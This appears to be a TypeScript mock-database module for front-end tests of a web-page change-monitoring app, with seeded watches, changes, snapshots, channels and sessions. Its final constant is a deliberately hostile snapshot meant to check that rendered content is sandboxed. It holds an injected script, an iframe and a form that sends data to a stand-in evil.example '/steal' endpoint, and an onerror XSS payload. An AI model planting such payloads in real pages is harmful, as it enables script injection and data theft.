import type {
  ApiToken,
  Channel,
  ChangeDetail,
  Delivery,
  Member,
  SessionInfo,
  SessionState,
  Workspace,
  Snapshot,
  Watch,
} from "../api/types";
import { makeChange, makeChannel, makeDelivery, makeSnapshot, makeWatch } from "./fixtures";

/** In-memory backend state for MSW handlers. Reset after every test. */
export interface Db {
  watches: Watch[];
  changes: ChangeDetail[];
  snapshots: Snapshot[];
  /** Snapshot id to stored body text. */
  bodies: Record<string, string>;
  checks: string[];
  channels: Channel[];
  /** Watch id to mapped channel ids. */
  watchChannels: Record<string, string[]>;
  deliveries: Delivery[];
  /** Every channel secret the API was sent, to prove it is never echoed. */
  secrets: string[];
  session: SessionState;
  tokens: ApiToken[];
  members: Member[];
  sessions: SessionInfo[];
  /** CSRF tokens sent on unsafe requests, in order. */
  csrfSeen: (string | null)[];
  /** The signed-in user's current password. */
  password: string;
  /** Workspaces the signed-in user belongs to. */
  workspaces: Workspace[];
}

/** The mock user's password until a test changes it. */
export const MOCK_PASSWORD = "correct horse battery";

export const CSRF = "csrf-test-token";

/** Signed in as the owner of the default workspace. */
export function ownerSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    authenticated: true,
    auth_mode: "password",
    setup_required: false,
    user: { id: "u-owner", email: "owner@example.com", display_name: "Olive Owner" },
    workspace: { id: "00000000-0000-0000-0000-000000000001", name: "Default" },
    role: "owner",
    csrf_token: CSRF,
    ...overrides,
  };
}

export function signedOut(setupRequired = false): SessionState {
  return {
    authenticated: false,
    auth_mode: "password",
    setup_required: setupRequired,
    user: null,
    workspace: null,
    role: null,
    csrf_token: null,
  };
}

function empty(): Db {
  return {
    watches: [],
    changes: [],
    snapshots: [],
    bodies: {},
    checks: [],
    channels: [],
    watchChannels: {},
    deliveries: [],
    secrets: [],
    session: ownerSession(),
    tokens: [],
    members: [
      {
        user_id: "u-owner",
        email: "owner@example.com",
        display_name: "Olive Owner",
        role: "owner",
        joined_at: "2026-12-01T10:00:00Z",
      },
    ],
    sessions: [
      {
        id: "s-1",
        ip: "203.0.113.5",
        user_agent: "Firefox on Linux",
        created_at: "2026-12-01T10:00:00Z",
        last_seen_at: "2026-12-11T10:00:00Z",
        expires_at: "2026-12-18T10:00:00Z",
        current: true,
      },
    ],
    csrfSeen: [],
    password: MOCK_PASSWORD,
    workspaces: [{ id: "00000000-0000-0000-0000-000000000001", name: "Default", role: "owner" }],
  };
}

export const db: Db = empty();

export function resetDb() {
  Object.assign(db, empty());
}

/** A small realistic dataset used by most screen tests. */
export function seedDefault() {
  const w1 = makeWatch();
  const w2 = makeWatch({
    id: "44444444-4444-4444-8444-444444444444",
    name: null,
    url: "https://status.example.org/very/long/path/that/should/wrap/on/narrow/screens?x=1",
    consecutive_failures: 3,
    last_error: "connection refused",
  });
  const w3 = makeWatch({
    id: "55555555-5555-4555-8555-555555555555",
    name: "Paused blog",
    url: "https://blog.example.net/",
    enabled: false,
    last_checked_at: null,
    last_changed_at: null,
  });
  db.watches = [w1, w2, w3];
  db.changes = [
    makeChange(),
    makeChange({
      id: "66666666-6666-4666-8666-666666666666",
      created_at: "2026-12-09T08:00:00Z",
      severity: "none",
      signals: [],
      reviewed_at: "2026-12-09T09:00:00Z",
      diff: "@@ -1 +1 @@\n-a\n+b\n",
    }),
    makeChange({
      id: "77777777-7777-4777-8777-777777777777",
      watch_id: w2.id,
      created_at: "2026-12-08T08:00:00Z",
      severity: "low",
    }),
  ];
  db.snapshots = [
    makeSnapshot(),
    makeSnapshot({
      id: "88888888-8888-4888-8888-888888888888",
      fetched_at: "2026-12-11T09:50:00Z",
      status_code: 503,
      content_hash: null,
      error: "HTTP 503 Service Unavailable",
    }),
  ];
  const ch1 = makeChannel();
  const ch2 = makeChannel({
    id: "aaaaaaa2-aaaa-4aaa-8aaa-aaaaaaaaaaa2",
    name: "Paused webhook",
    config: { url: "https://hooks.example.net/lookout" },
    enabled: false,
    min_severity: "high",
  });
  db.channels = [ch1, ch2];
  db.watchChannels = { [w1.id]: [ch1.id] };
  db.deliveries = [
    makeDelivery(),
    makeDelivery({
      id: "ddddddd2-dddd-4ddd-8ddd-ddddddddddd2",
      channel_id: ch2.id,
      channel_name: ch2.name,
      status: "dead",
      attempts: 6,
      last_status_code: 500,
      last_error: "receiver returned HTTP 500",
      sent_at: null,
    }),
  ];
  db.bodies = {
    [SNAP_BEFORE]: "<h1>Welcome</h1>\n<p>Footer</p>\n",
    [SNAP_AFTER]: HOSTILE_BODY,
  };
  return { w1, w2, w3, ch1, ch2 };
}

export const SNAP_BEFORE = "99999999-9999-4999-8999-999999999991";
export const SNAP_AFTER = "99999999-9999-4999-8999-999999999992";

/** A defaced snapshot with script, iframe and a form: must never run or submit. */
export const HOSTILE_BODY = [
  "<h1>Hacked by nobody</h1>",
  "<script>window.__pwned = 1; parent.__pwned = 1;</script>",
  '<iframe src="https://evil.example/frame"></iframe>',
  '<form action="https://evil.example/steal"><input name="p"><button>Go</button></form>',
  '<img src=x onerror="parent.__pwned=1">',
  "",
].join("\n");
